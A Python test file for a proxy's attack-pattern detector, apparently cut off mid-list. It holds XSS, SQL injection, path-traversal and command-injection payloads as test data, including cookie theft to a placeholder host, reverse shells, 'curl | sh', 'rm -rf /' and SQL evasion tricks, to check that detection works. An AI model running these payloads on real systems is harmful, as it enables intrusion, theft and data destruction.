"""The attack patterns of the test actions: what a security test sends (xss, sqli, path-traversal, command-injection,
destructive-http, destructive-sql), found in a request's path, query, body, headers and cookies in every form a payload
may take (percent, double percent, plus, escapes, entities, base64, hex), with the limits stated.

Each detector has a corpus of positives and one of negatives (what looks alike but is no attack: English that uses the
words, code, JSON). The corpora are the specification: a false positive is a bug as much as a miss is. Payload strings
here are payloads; the hosts of the other tests are example.org and 192.0.2.x."""
import base64
import gzip
import importlib.util
import json
import time
import zlib
from pathlib import Path

import pytest

import test_proxy as tp

rt = tp.rt
ROOT = Path(__file__).resolve().parents[1]


def still():
    """A clock that stands: what a test searches is searched whole, however slow the machine (the time limit
    itself: test_the_time_is_bounded's own clock; release CI 2026-12-26, a busy runner passed the
    end of a 4000-string body unread)."""
    return 0.0


def found(category, payload, place="body", content_type="text/plain"):
    """The set of labels of CATEGORY the payload, sent as the text BODY (or as the query value), carries."""
    if place == "query":
        items, _, _ = rt.attack_search("GET", "/?x=" + payload, [], b"", "", {category}, clock=still)
    else:
        items, _, _ = rt.attack_search("POST", "/", [], payload.encode("utf-8"), content_type, {category},
                                       clock=still)
    return {item["label"] for item in items if item["category"] == category}


# -- sqli --

SQLI_POSITIVE = [
    ("' OR 1=1--", "tautology"), ("' or '1'='1", "tautology"), ("1 OR 1=1", "tautology"), ('" or ""="', "tautology"),
    ("') OR ('a'='a", "tautology"), ("x' OR 2>1 --", "tautology"), ("1 AND 5678=5678", "tautology"),
    ("1 AND 1234=4321", "tautology"), ("1' AND 'a'='a", "tautology"), ("' OR 'x' LIKE 'x", "tautology"),
    ("admin'--", "comment-terminator"), ("admin' -- ", "comment-terminator"), ("admin'#", "comment-terminator"),
    ("1' UNION SELECT NULL,NULL--", "union-select"), ("1 UNION ALL SELECT username,password FROM users", "union-select"),
    ("1/**/UNION/**/SELECT/**/1,2", "union-select"), ("1 union(select 1,2)", "union-select"),
    ("1%0aUNION%0aSELECT%0a1", "union-select"),
    ("'; WAITFOR DELAY '0:0:5'--", "time-based"), ("1 AND SLEEP(5)", "time-based"), ("1;SELECT pg_sleep(5)", "time-based"),
    ("1 AND BENCHMARK(5000000,MD5(1))", "time-based"), ("1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -", "time-based"),
    ("0' XOR (if(now()=sysdate(),sleep(5),0))XOR'Z", "time-based"),
    ("' AND extractvalue(1,concat(0x7e,version()))--", "error-based"),
    ("' AND updatexml(1,concat(0x7e,(select user())),1)--", "error-based"),
    ("1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM t GROUP BY x)a)", "error-based"),
    ("' UNION SELECT table_name FROM information_schema.tables--", "schema-probe"), ("SELECT @@version", "schema-probe"),
    ("1 and (select count(*) from sqlite_master)>0", "schema-probe"),
    ("' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--", "boolean-blind"),
    ("1 AND IF(1=1,SLEEP(2),0)", "boolean-blind"), ("1' ORDER BY 5--", "order-by-probe"),
]
SQLI_NEGATIVE = [
    "hello world", "select the best option", "union members meet on Monday", "John O'Brien", "Rock 'n' Roll",
    "this or that", "rock and roll", "a=1&b=2", "SELECT name FROM users WHERE id = 5", "Order by date",
    "I need to sleep (8 hours)", "She said 'hi' -- then left", "it's 5 o'clock", '{"name":"O\'Reilly","age":3}',
    "the exp function is used", "convert the file to PDF", "if you want, we can meet", "a case when it rains",
    "mysql is a database", "SELECT * FROM orders ORDER BY created DESC", "Tom and Jerry", "x = 1 or y = 2",
]


@pytest.mark.parametrize("payload,label", SQLI_POSITIVE)
def test_sqli_finds(payload, label):
    assert label in found("sqli", payload), payload


@pytest.mark.parametrize("payload", SQLI_NEGATIVE)
def test_sqli_leaves_alone(payload):
    assert found("sqli", payload) == set(), payload


# -- destructive-sql --

DESTRUCTIVE_SQL_POSITIVE = [
    ("'; DROP TABLE users--", "drop"), ("1; DROP DATABASE prod", "drop"), ("DROP TABLE IF EXISTS users", "drop"),
    ("drop/**/table users", "drop"), ("DrOp TaBlE users", "drop"), ("DROP\tTABLE\nusers", "drop"),
    ("/*!50000DROP*/ TABLE x", "drop"), ("DROP%20TABLE%20users", "drop"), ("DROP+TABLE+users", "drop"),
    ("'; TRUNCATE TABLE logs;--", "truncate"), ("TRUNCATE users;", "truncate"),
    ("DELETE FROM users", "delete"), ("1; DELETE FROM accounts--", "delete"), ("DELETE\tFROM\tusers", "delete"),
    ("DELETE/**/FROM/**/users", "delete"), ("delete from `users` where id=1", "delete"),
    ("ALTER TABLE users ADD COLUMN x INT", "alter"),
    ("ALTER USER root IDENTIFIED BY 'x'", "user"), ("CREATE USER 'hacker'@'%' IDENTIFIED BY 'pw'", "user"),
    ("DROP USER bob;", "user"), ("create role admin superuser", "user"),
    ("GRANT ALL PRIVILEGES ON *.* TO 'x'@'%'", "grant"), ("GRANT SELECT ON db.* TO bob", "grant"),
    ("REVOKE INSERT ON db.* FROM bob", "grant"),
    ("UPDATE users SET admin=1", "update"), ("UPDATE users SET admin=1 WHERE id=5", "update-with-where"),
    ("INSERT INTO users(name) VALUES('x')", "insert"), ("INSERT INTO users VALUES (1,2)", "insert"),
    ("insert ignore into t select * from u", "insert"),
    ("EXEC xp_cmdshell 'dir'", "admin"), ("EXEC sp_configure 'show advanced options',1", "admin"),
    ("SET GLOBAL general_log = 'ON'", "admin"),
    ("SELECT 1 INTO OUTFILE '/var/www/x.php'", "file"), ("SELECT x INTO DUMPFILE '/tmp/x'", "file"),
    ("LOAD DATA INFILE '/etc/passwd' INTO TABLE t", "file"), ("COPY t TO PROGRAM 'id'", "file"),
    ("'; SHUTDOWN--", "shutdown"), ("SHUTDOWN WITH NOWAIT", "shutdown"),
]
DESTRUCTIVE_SQL_NEGATIVE = [
    "delete from the list", "update the set of rules", "insert into the slot", "I want to truncate the text",
    "grant access to the user", "create user accounts", "select * from users", "SELECT name FROM t WHERE id=1",
    "shutdown the server", "shutdown", "drop it", "the table is dropped", "alter the plan", "update: set later",
    '{"action":"delete","from":"a"}', "copy the file to the folder", "insert coin", "Update your profile",
    "revoke the permission", "load the data from the file", "grant me this wish", "ALTER EGO",
]


@pytest.mark.parametrize("payload,label", DESTRUCTIVE_SQL_POSITIVE)
def test_destructive_sql_finds(payload, label):
    assert label in found("destructive-sql", payload) | found("destructive-sql", payload, "query"), payload


@pytest.mark.parametrize("payload", DESTRUCTIVE_SQL_NEGATIVE)
def test_destructive_sql_leaves_alone(payload):
    assert found("destructive-sql", payload) == set(), payload


def test_an_update_with_a_where_is_its_own_label_and_without_one_the_other():
    assert found("destructive-sql", "UPDATE t SET a=1 WHERE b=2") == {"update-with-where"}
    assert found("destructive-sql", "UPDATE t SET a=1") == {"update"}
    assert found("destructive-sql", "UPDATE t SET a=1; SELECT 1 WHERE x") == {"update"}  # (the where is another statement)


def test_a_read_only_injection_is_no_destructive_sql_and_the_reverse():
    assert found("destructive-sql", "' OR 1=1-- ") == set() and found("destructive-sql", "1 UNION SELECT 1,2") == set()
    assert found("sqli", "'; DROP TABLE users;") == set()  # (no sqli: the destructive one has its own category)


# -- xss --

XSS_POSITIVE = [
    ("<script>alert(1)</script>", "script-tag"), ("<SCRIPT SRC=//x.example.org/a.js></SCRIPT>", "script-tag"),
    ("< script >alert(1)", "script-tag"),
    ("<img src=x onerror=alert(1)>", "event-handler"), ("<body onload=alert(1)>", "event-handler"),
    ("<details open ontoggle=alert(1)>", "event-handler"), ("<input autofocus onfocus=alert(1)>", "event-handler"),
    ('" onmouseover="alert(1)', "event-handler"), ("' autofocus onfocus='alert(1)", "event-handler"),
    ("<svg/onload=alert(1)>", "svg-onload"), ("<svg onload=alert(1)>", "svg-onload"), ('"><svg onload=alert(1)>', "svg-onload"),
    ("javascript:alert(1)", "javascript-url"), ('<a href="javascript:void(0)">x</a>', "javascript-url"),
    ("java\tscript:alert(1)", "javascript-url"), ("jav&#x09;ascript:alert(1)", "javascript-url"),
    ("&#106;avascript:alert(1)", "javascript-url"), ("data:text/html,<b>x</b>", "javascript-url"),
    ('<iframe srcdoc="<b>x</b>">', "html-injection"),
    ('<meta http-equiv="refresh" content="0;url=javascript:alert(1)">', "html-injection"),
    ('<a href="javascript:alert(1)">', "javascript-url"),
    ("'-alert(1)-'", "js-call"), ("prompt(1)", "js-call"), ("confirm`1`", "js-call"),
    ("\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", "script-tag"),
    ("%3Cscript%3Ealert(1)%3C%2Fscript%3E", "script-tag"), ("%253Cscript%253Ealert(1)", "script-tag"),
    ("&lt;script&gt;alert(1)&lt;/script&gt;", "script-tag"), ("\\x3cscript\\x3ealert(1)", "script-tag"),
    ("%u003cscript%u003ealert(1)", "script-tag"),
    (base64.b64encode(b"<script>alert(1)</script>").decode(), "script-tag"),
    ("jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>"
     "\\x3csVg/<sVg/oNloAd=alert()//>\\x3e", "polyglot"),
    ("<img src=x onerror=fetch('//x.example.org/?c='+document.cookie)>", "event-handler"),
]
XSS_NEGATIVE = [
    "I like scripting", "javascript is a language", "JavaScript: The Good Parts", "onclick handlers are bad",
    "5 < 6 and 7 > 3", "<b>bold</b>", "<p>Hello</p>", "<a href='https://example.org'>link</a>",
    "<img src='a.png' alt='x'>", "on = 5", "the confirm button", "alert level 3", "prompt(s) are shown", "x.onload = null",
    '<div class="on">', "A & B", "price < 10", "the script of the play", "use a <br> tag", "online = yes",
    '{"title":"Alert","onboarding":true}', "confirm the order", "Fish & Chips <3",
]


@pytest.mark.parametrize("payload,label", XSS_POSITIVE)
def test_xss_finds(payload, label):
    assert label in found("xss", payload) | found("xss", payload, "query"), payload


@pytest.mark.parametrize("payload", XSS_NEGATIVE)
def test_xss_leaves_alone(payload):
    assert found("xss", payload) == set(), payload


# -- path traversal --

TRAVERSAL_POSITIVE = [
    ("../../../etc/passwd", "dot-dot"), ("..\\..\\windows\\win.ini", "dot-dot"), ("....//....//etc/passwd", "dot-dot"),
    ("..;/..;/admin", "dot-dot"), ("%2e%2e%2f%2e%2e%2fetc%2fpasswd", "dot-dot"), ("%252e%252e%252fetc/passwd", "dot-dot"),
    ("..%c0%af..%c0%afetc/passwd", "dot-dot"), ("..%5c..%5cwindows%5cwin.ini", "dot-dot"),
    ("\\u002e\\u002e/\\u002e\\u002e/etc/passwd", "dot-dot"), ("%2e%2e%5c", "dot-dot"), ("%c0%ae%c0%ae/", "dot-dot"),
    (base64.b64encode(b"../../etc/passwd").decode(), "dot-dot"),
    ("/etc/passwd", "sensitive-file"), ("/proc/self/environ", "sensitive-file"), ("C:\\Windows\\win.ini", "sensitive-file"),
    ("/var/log/auth.log", "sensitive-file"), ("/home/bob/.ssh/id_rsa", "sensitive-file"),
    ("/WEB-INF/web.xml", "sensitive-file"), ("file=/etc/shadow", "sensitive-file"),
    ("php://filter/convert.base64-encode/resource=index.php", "wrapper"), ("expect://id", "wrapper"),
    ("file.php%00.jpg", "null-byte"), ("a\\u0000b", "null-byte"), ("x\\x00.png", "null-byte"),
]
TRAVERSAL_NEGATIVE = [
    "Loading.../done", "version 1..2", "a..b/c", "C:\\Users\\bob\\file.txt", "/usr/local/bin/tool", "/home/bob/project",
    "etc passwd are words", "the passwd file", "https://example.org/a/b/c", "wait... /done", "1...2", "see page 3..5",
    "/etcetera/passwords", "dots: ...", "foo/./bar", "a/b/../c".replace("..", "x"), "my.etc/passwd.txt",
]


@pytest.mark.parametrize("payload,label", TRAVERSAL_POSITIVE)
def test_path_traversal_finds(payload, label):
    assert label in found("path-traversal", payload) | found("path-traversal", payload, "query"), payload


@pytest.mark.parametrize("payload", TRAVERSAL_NEGATIVE)
def test_path_traversal_leaves_alone(payload):
    assert found("path-traversal", payload) == set(), payload


# -- command injection --

COMMAND_POSITIVE = [
    (";id", "separator-command"), ("; id", "separator-command"), ("|whoami", "separator-command"),
    ("||whoami", "separator-command"), ("&& whoami", "separator-command"), ("&&curl http://x.example.org/a", "separator-command"),
    ("127.0.0.1; ls -la", "separator-command"), ("a;curl 192.0.2.1", "separator-command"),
    ("; cat /etc/passwd", "separator-command"), ("x\nwhoami", "separator-command"), ("%0awhoami", "separator-command"),
    ("|sleep 5", "separator-command"), ("; ping -c 5 192.0.2.1", "separator-command"), (";wget http://x.example.org/s", "separator-command"),
    ("| powershell -enc AAAA", "separator-command"), ("a; sh -c 'id'", "separator-command"),
    ("`id`", "command-substitution"), ("$(whoami)", "command-substitution"), ("$(sleep 5)", "command-substitution"),
    ("`cat /etc/passwd`", "command-substitution"),
    ("; nc -e /bin/sh 192.0.2.1 4444", "reverse-shell"), ("bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "reverse-shell"),
    ("python -c 'import socket,os,pty'", "reverse-shell"), ("curl http://x.example.org/s | sh", "reverse-shell"),
    ("mkfifo /tmp/f", "reverse-shell"),
    (";${IFS}cat${IFS}/etc/passwd", "shell-evasion"), ("{cat,/etc/passwd}", "shell-evasion"), ("wh''oami", "shell-evasion"),
    ("; rm -rf /", "destructive-commands"), ("rm -rf /*", "destructive-commands"), ("; mkfs.ext4 /dev/sda1", "destructive-commands"),
    ("dd if=/dev/zero of=/dev/sda", "destructive-commands"), (":(){ :|:& };:", "destructive-commands"),
    ("; shutdown -h now", "destructive-commands"), ("| reboot", "destructive-commands"), ("chmod -R 777 /", "destructive-commands"),
    ("format c:", "destructive-commands"), ("del /f /s /q C:\\*", "destructive-commands"), ("> /dev/sda", "destructive-commands"),
    ("kill -9 -1", "destructive-commands"), ("rm -r /var", "destructive-commands"), ("; poweroff", "destructive-commands"),
]
COMMAND_NEGATIVE = [
    "id=5", "a=1;id=2", "rock; and roll", "cats | dogs", "| id | name |", "this is a sentence; however it ends",
    "echo location", "ls is a command", "The user; admin", "foo && bar", "x | y", "100% sure", "a;b", "format of the file",
    "rm", "halt the process", "removing files", "dd/mm/yyyy", "Q&A", "R&D", "Tom & Jerry", "reboot the server later",
    "shutdown time", "see you; find the key", "bash is a shell", "id", "curl is a tool", "Hello; World", "a || b is or",
    "grep -r pattern .", "ls -la",
]


@pytest.mark.parametrize("payload,label", COMMAND_POSITIVE)
def test_command_injection_finds(payload, label):
    assert label in found("command-injection", payload) | found("command-injection", payload, "query"), payload


@pytest.mark.parametrize("payload", COMMAND_NEGATIVE)
def test_command_injection_leaves_alone(payload):
    assert found("command-injection", payload) == set(), payload


# -- destructive-http --

def http(method, target="/", headers=(), post_paths=True):
    return sorted({label for label, _ in rt.attack_http(method, target, list(headers), post_paths)})


def test_destructive_http_methods():
    assert http("DELETE") == ["delete"] and http("PUT") == ["put"] and http("PATCH") == ["patch"]
    assert http("PROPFIND") == http("MOVE") == http("COPY") == ["webdav"]
    assert http("GET") == http("POST") == http("HEAD") == http("OPTIONS") == []
    assert http("delete") == ["delete"]


def test_destructive_http_through_a_method_override():
    assert http("POST", "/x", [("X-HTTP-Method-Override", "DELETE")]) == ["delete"]
    assert http("POST", "/x?_method=PUT") == ["put"]
    assert http("POST", "/x", [("X-Method-Override", "get")]) == []


@pytest.mark.parametrize("path,hit", [
    ("/api/users/5/delete", True), ("/deleteUser", True), ("/admin/remove-item", True), ("/removeUser", True),
    ("/x/destroy", True), ("/purge_cache", True), ("/api/%64elete", True), ("/login", False), ("/dropdown", False),
    ("/undelete", False), ("/api/deleted", False), ("/removal-policy", False), ("/", False)])
def test_destructive_http_post_to_delete_paths(path, hit):
    assert (http("POST", path) == ["post-paths"]) == hit, path
    assert http("GET", path) == []
    assert http("POST", path, post_paths=False) == []


# -- the decodings, the places --

def test_every_place_is_searched():
    for target, headers, body, kind, where in [
            ("/a%27%20UNION%20SELECT%201/b", [], b"", "", "path"),
            ("/?q=1%27+UNION+SELECT+1", [], b"", "", "query"),
            ("/", [("X-Custom", "1' UNION SELECT 1")], b"", "", "header x-custom"),
            ("/", [("User-Agent", "1' UNION SELECT 1")], b"", "", "header user-agent"),
            ("/", [("Cookie", "a=b; sid=1' UNION SELECT 1")], b"", "", "cookie"),
            ("/", [], b"q=1%27+UNION+SELECT+1&z=2", "application/x-www-form-urlencoded", "body"),
            ("/", [], b'{"a":{"b":["1\' UNION SELECT 1"]}}', "application/json", "body"),
            ("/", [], b'{"a":"1\\u0027 UNION SELECT 1"}', "application/json", "body"),
            ("/", [], b"<q>1' UNION SELECT 1</q>", "application/xml", "body"),
            ("/", [], b"--B\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\n1' UNION SELECT 1\r\n--B--\r\n",
             "multipart/form-data; boundary=B", "body")]:
        items, _, _ = rt.attack_search("POST", target, headers, body, kind, {"sqli"})
        assert items and items[0]["where"] == where, (target, items)


def test_the_standard_headers_and_a_binary_body_are_not_searched():
    items, _, _ = rt.attack_search("GET", "/", [("Content-Length", "1' UNION SELECT 1"), ("Accept-Encoding", "1' UNION SELECT 1")],
                                   b"\x89PNG\r\n\x1a\n\x00\x00 1' UNION SELECT 1", "application/octet-stream", {"sqli"})
    assert items == []


def test_a_filename_in_a_multipart_body_is_searched_for_traversal():
    body = (b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"../../etc/cron.d/x\"\r\n"
            b"Content-Type: application/octet-stream\r\n\r\nbinary\r\n--B--\r\n")
    items, _, _ = rt.attack_search("POST", "/", [], body, "multipart/form-data; boundary=B", {"path-traversal"})
    assert [(i["label"], i["where"]) for i in items] == [("dot-dot", "body filename")]


def test_encodings_are_named_in_the_finding():
    def encoding(payload):
        return rt.attack_search("GET", "/?x=" + payload, [], b"", "", {"xss"})[0][0]["encoding"]
    assert encoding("<script>") == "plain" or encoding("<script>") == "percent"  # (a literal < in a query: as sent)
    assert encoding("%3Cscript%3E") == "percent" and encoding("%253Cscript%253E") == "percent-2"
    assert encoding("%25253Cscript%25253E") == "percent-3"
    assert encoding(base64.b64encode(b"<script>alert(1)</script>").decode()) == "base64"
    assert encoding(b"<script>alert(1)</script>".hex()) == "hex"


def test_a_finding_shows_a_short_excerpt_and_never_a_secret():
    token = "sk-ant-api03-" + "A" * 80
    items, _, _ = rt.attack_search("GET", "/?x=" + "UNION SELECT " + token, [], b"", "", {"sqli"})
    assert items and token not in repr(items) and len(items[0]["excerpt"]) <= rt.ATTACK_EXCERPT
    long_payload = "1 UNION SELECT " + "x" * 500
    items, _, _ = rt.attack_search("GET", "/?x=" + long_payload, [], b"", "", {"sqli"})
    assert len(items[0]["excerpt"]) <= rt.ATTACK_EXCERPT


# -- the limits --

def test_the_findings_are_counted_and_the_record_holds_a_few():
    many = "&".join(f"p{i}=1 UNION SELECT {i}" for i in range(100))
    items, count, _ = rt.attack_search("GET", "/?" + many, [], b"", "", {"sqli"})
    assert len(items) == rt.ATTACK_FOUND and count == 100


def test_a_body_past_the_limit_is_cut_and_says_so():
    late = b"x" * (rt.ATTACK_BODY_LIMIT + 10) + b" 1 UNION SELECT 1"
    items, _, truncated = rt.attack_search("POST", "/", [], late, "text/plain", {"sqli"})
    assert items == [] and truncated == "size"
    early = b"1 UNION SELECT 1 " + b"x" * (rt.ATTACK_BODY_LIMIT + 10)
    items, _, truncated = rt.attack_search("POST", "/", [], early, "text/plain", {"sqli"})
    assert [i["label"] for i in items] == ["union-select"] and truncated == "size"


def test_the_time_is_bounded():
    ticks = iter(range(0, 1000))
    items, _, truncated = rt.attack_search("GET", "/?" + "&".join(f"p{i}=1" for i in range(50)), [], b"", "",
                                           {"sqli", "xss"}, clock=lambda: next(ticks) * 0.2, limit=0.5)
    assert truncated == "time"


@pytest.mark.parametrize("kind", ["text/plain", "application/json", "application/x-www-form-urlencoded"])
def test_a_one_megabyte_body_is_searched_within_the_stated_time(kind):
    """The stated bound (ATTACK_TIME_LIMIT, 0.5 s) holds with everything on, for text a real body might be."""
    words = b"The quick brown fox; jumps over a lazy dog - id=5 | name 1 or 2 and select the best union <b>hi</b> ../x "
    if kind == "application/json":
        body = b'{"items":[' + b",".join(b'{"t":"' + words[:90] + b'","n":%d}' % i for i in range(12000))[:1_000_000] + b'""]}'
    elif kind == "application/x-www-form-urlencoded":
        body = b"&".join(b"p%d=" % i + words[:80].replace(b" ", b"+") for i in range(12000))[:1_000_000]
    else:
        body = (words * 11000)[:1_000_000]
    assert len(body) >= 990_000
    everything = {"xss", "sqli", "path-traversal", "command-injection", "destructive-http", "destructive-sql"}
    started = time.monotonic()
    rt.attack_search("POST", "/", [], body, kind, everything)
    took = time.monotonic() - started
    assert took < rt.ATTACK_TIME_LIMIT + 1.0, took


def test_hostile_text_does_not_run_long():
    """Text built to make a pattern backtrack: long runs of the characters the patterns use."""
    for text in ("'" * 50000, " " * 50000, "<a " * 20000, "or " * 30000, "\\" * 50000, "%" * 50000, "(" * 50000,
                 "select " * 20000, "union " * 20000, ";" * 50000, "A" * 4000 + "=" * 3, "0" * 50000, "..;/" * 20000):
        started = time.monotonic()
        rt.attack_search("POST", "/", [], text.encode(), "text/plain",
                         {"xss", "sqli", "path-traversal", "command-injection", "destructive-sql"})
        assert time.monotonic() - started < rt.ATTACK_TIME_LIMIT + 1.0, text[:10]


# -- the values: base, +except, +allow --

def test_a_value_is_a_base_with_optional_modifiers():
    assert rt.attack_value("sqli", "block") == ("block", {}, ())
    assert rt.attack_value("sqli", "allow+except=destructive-sql") == ("allow", {"destructive-sql": "block"}, ())
    assert rt.attack_value("sqli", "allow+except=destructive-sql:ask") == ("allow", {"destructive-sql": "ask"}, ())
    assert rt.attack_value("command-injection", "allow+except=destructive-commands")[1] == {"destructive-commands": "block"}
    assert rt.attack_value("destructive-sql", "block+allow=update-with-where,insert") == (
        "block", {}, ("update-with-where", "insert"))
    for bad in ("deny", "allow+except=nothing", "allow+except=", "xss", "allow+allow=x", "block+allow=bogus",
                "allow+except=destructive-sql+except=destructive-sql", "allow+allow=drop", "ask+except=destructive-sql:no"):
        category = "destructive-sql" if bad.startswith(("block", "allow+allow")) else "sqli"
        with pytest.raises(ValueError):
            rt.attack_value(category, bad)
    with pytest.raises(ValueError):
        rt.attack_value("xss", "allow+except=destructive-sql")  # (xss has no sub-rule to hold back)
    assert rt.decide_value_ok("sqli", "allow+except=destructive-sql") and not rt.decide_value_ok("sqli", "deny")


def plan(decided, host="app.example.org"):
    return rt.attack_plan(decided, host)


def test_nothing_is_looked_for_without_a_decision():
    assert rt.attack_wanted(plan({})) == set()
    assert rt.attack_wanted(plan({"embedded-urls": "block", "relays": "allow"})) == set()
    assert rt.attack_wanted(plan({"sqli": "allow"})) == set()  # (allow: let pass, not looked for)


def test_a_decision_names_what_is_looked_for():
    assert rt.attack_wanted(plan({"sqli": "block"})) == {"sqli"}
    assert rt.attack_wanted(plan({"sqli@example.org": "report"}, "app.example.org")) == {"sqli"}
    assert rt.attack_wanted(plan({"sqli@example.org": "report"}, "other.example.net")) == set()
    assert rt.attack_wanted(plan({"sqli": "allow+except=destructive-sql"})) == {"destructive-sql"}
    assert rt.attack_wanted(plan({"command-injection": "allow+except=destructive-commands"})) == {"command-injection"}
    assert rt.attack_wanted(plan({"destructive-http": "ask"})) == {"destructive-http"}


def test_test_actions_switch_the_four_injection_categories_on_as_report_and_leave_the_destructive_ones():
    assert rt.attack_wanted(plan({"test-actions": "all"})) == {"xss", "sqli", "path-traversal", "command-injection"}
    assert plan({"test-actions": "all"})["sqli"]["base"] == "report"
    assert rt.attack_wanted(plan({"test-actions": "sqli,destructive-sql"})) == {"sqli"}  # (naming the destructive one allows it)
    assert plan({"test-actions": "destructive-sql"})["destructive-sql"]["base"] == "allow"
    assert rt.attack_wanted(plan({"test-actions": "none"})) == set()
    # the kind's own decision is more specific than the set, a host's more than the run's
    both = plan({"test-actions": "all", "sqli": "block"})
    assert both["sqli"]["base"] == "block" and both["xss"]["base"] == "report"
    assert plan({"sqli": "block", "sqli@example.org": "allow"})["sqli"]["base"] == "allow"


def judged(decided, payloads, host="app.example.org"):
    p = plan(decided, host)
    items = []
    for category, payload in payloads:
        items += [dict(i) for i in rt.attack_search("POST", "/", [], payload.encode(), "text/plain", rt.attack_wanted(p))[0]
                  if i["category"] == category]
    return [(i["category"], i["label"], i["action"], i["lift"]) for i in rt.attack_judge(p, items)]


def test_sqli_allowed_except_destructive_sql_is_the_users_example():
    decided = {"sqli@example.org": "allow+except=destructive-sql"}
    assert judged(decided, [("sqli", "' OR 1=1--")]) == []
    assert judged(decided, [("destructive-sql", "'; DROP TABLE users--")]) == [("destructive-sql", "drop", "block", "sqli")]
    assert judged(decided, [("destructive-sql", "'; DELETE FROM users--")]) == [("destructive-sql", "delete", "block", "sqli")]
    asked = {"sqli": "allow+except=destructive-sql:ask"}
    assert judged(asked, [("destructive-sql", "x; DROP TABLE u")])[0][2] == "ask"


def test_a_decision_of_the_sub_rules_own_category_replaces_the_exception():
    decided = {"sqli": "allow+except=destructive-sql", "destructive-sql": "allow"}
    assert rt.attack_wanted(plan(decided)) == {"destructive-sql"}
    assert judged(decided, [("destructive-sql", "x; DROP TABLE u")]) == []  # (lifted alone)
    decided = {"sqli": "allow+except=destructive-sql", "destructive-sql": "block"}
    assert judged(decided, [("destructive-sql", "x; DROP TABLE u")]) == [("destructive-sql", "drop", "block", "destructive-sql")]
    host = {"sqli": "allow+except=destructive-sql", "destructive-sql@example.org": "ask"}
    assert judged(host, [("destructive-sql", "x; DROP TABLE u")])[0][2:] == ("ask", "destructive-sql")


def test_allow_labels_let_some_of_a_blocked_category_pass():
    decided = {"destructive-sql": "block+allow=update-with-where,insert"}
    assert judged(decided, [("destructive-sql", "UPDATE t SET a=1 WHERE b=2")]) == []
    assert judged(decided, [("destructive-sql", "UPDATE t SET a=1")])[0][:3] == ("destructive-sql", "update", "block")
    assert judged({"destructive-http": "ask+allow=put,patch"}, []) == []


def test_command_injection_allowed_except_destructive_commands():
    decided = {"command-injection": "allow+except=destructive-commands"}
    assert judged(decided, [("command-injection", "; id")]) == []
    assert judged(decided, [("command-injection", "; rm -rf /")]) == [
        ("command-injection", "destructive-commands", "block", "command-injection")]


def test_the_strictest_reading_wins_and_report_only_records():
    decided = {"sqli": "report", "destructive-sql": "block"}
    got = judged(decided, [("sqli", "' OR 1=1--"), ("destructive-sql", "x; DROP TABLE u")])
    assert ("sqli", "tautology", "report", "sqli") in got and ("destructive-sql", "drop", "block", "destructive-sql") in got


# -- the words a refusal says --

def test_a_refusal_names_the_decision_that_lifts_it_and_the_policy_that_forbids_it():
    items = [{"category": "destructive-sql", "label": "drop", "where": "query", "param": "id", "encoding": "percent",
              "excerpt": "; DROP TABLE u", "action": "block", "decided": "sqli@example.org", "lift": "sqli"}]
    text = rt.attack_unblock(items, "app.example.org")
    assert "--decide sqli@app.example.org=allow" in text and "approvals kinds RUN sqli@app.example.org=allow" in text
    assert "Security test allowances" in text
    held = rt.attack_unblock(items, "app.example.org", forbid=["sqli"])
    assert "forbids loosening sqli" in held and "--decide" not in held
    why = rt.attack_why(items, "app.example.org")
    assert why.startswith("security test pattern refused") and "destructive-sql (drop, in its query id" in why


# -- the models stay alike --

def test_the_attack_categories_are_registered_and_detected_in_the_model():
    spec = importlib.util.spec_from_file_location("test_actions_for_attack", ROOT / "sandbox/test_actions.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    for category in rt.ATTACK_CATEGORIES:
        action = module.BY_ID[category]
        assert action["detected"] and action["decide"] == category and rt.TEST_ACTION_KIND[category] == category
        assert set(action["values"]) == set(rt.ATTACK_BASES) and rt.GUARD_VALUES[category] == rt.ATTACK_BASES
        assert module.PENTEST_PRESET[category] == rt.PENTEST_VALUES[category]
    assert rt.TEST_ACTION_FUTURE == ()


# -- evasion: what a test sends to get past the detectors (review 1, 2026-12-10) --
# Every payload here once passed. The ones that matter most are the pentest presets' own: destructive SQL (sqli allowed),
# destructive commands (command-injection allowed), destructive HTTP, and an embedded URL (tests/test_url_guard.py).

EVADED_SQL = [
    # a comment between the words holds no SQL (only /*! */ does), however long; line comments end at the line
    ("DROP/*x*/TABLE users", "drop"), ("DROP/*foo*/ /*bar*/TABLE users", "drop"), ("DROP /* /* */ TABLE users", "drop"),
    ("DROP/*" + "x" * 300 + "*/TABLE users", "drop"), ("DELETE/*a b c*/FROM/*d*/users", "delete"),
    ("DROP -- c\nTABLE users", "drop"), ("drop--\ntable users", "drop"), ("drop#\ntable users", "drop"),
    ("DROP -- c\r\nTABLE users", "drop"), ("/*!50000DROP*/ /*!50000TABLE*/ users", "drop"),
    ("/*M!100100 DROP TABLE users */", "drop"),
    # white space of other databases: %a0 (Latin-1 MySQL) and the Unicode spaces
    ("DROP%a0TABLE%a0users", "drop"), ("DROP%0bTABLE%0cusers", "drop"), ("DROP%e2%80%80TABLE users", "drop"),
    # full-width letters (an application that normalizes), a name written with them
    ("ＤＲＯＰ ＴＡＢＬＥ users", "drop"), ("ｄｒｏｐ table users", "drop"), ("DELETE　FROM　users", "delete"),
    # what builds a keyword: concatenation, CHAR(), CHR(), a hex literal
    ("'; EXEC('DR'+'OP TABLE users')--", "drop"), ("PREPARE s FROM CONCAT('DR','OP TABLE users'); EXECUTE s", "drop"),
    ("EXEC('DR' || 'OP TABLE users')", "drop"), ("'; EXEC(CHAR(68,82,79,80,32,84,65,66,76,69,32,117,115,101,114,115))--", "drop"),
    ("EXEC(CHR(68)||CHR(82)||CHR(79)||CHR(80)||' TABLE users')", "drop"),
    ("DECLARE @q VARCHAR(99);SET @q=0x44524f50205441424c45207573657273; EXEC(@q)", "drop"),
    ("SET @q=0x44454c4554452046524f4d207573657273; EXEC(@q)", "delete"),
    # other object kinds
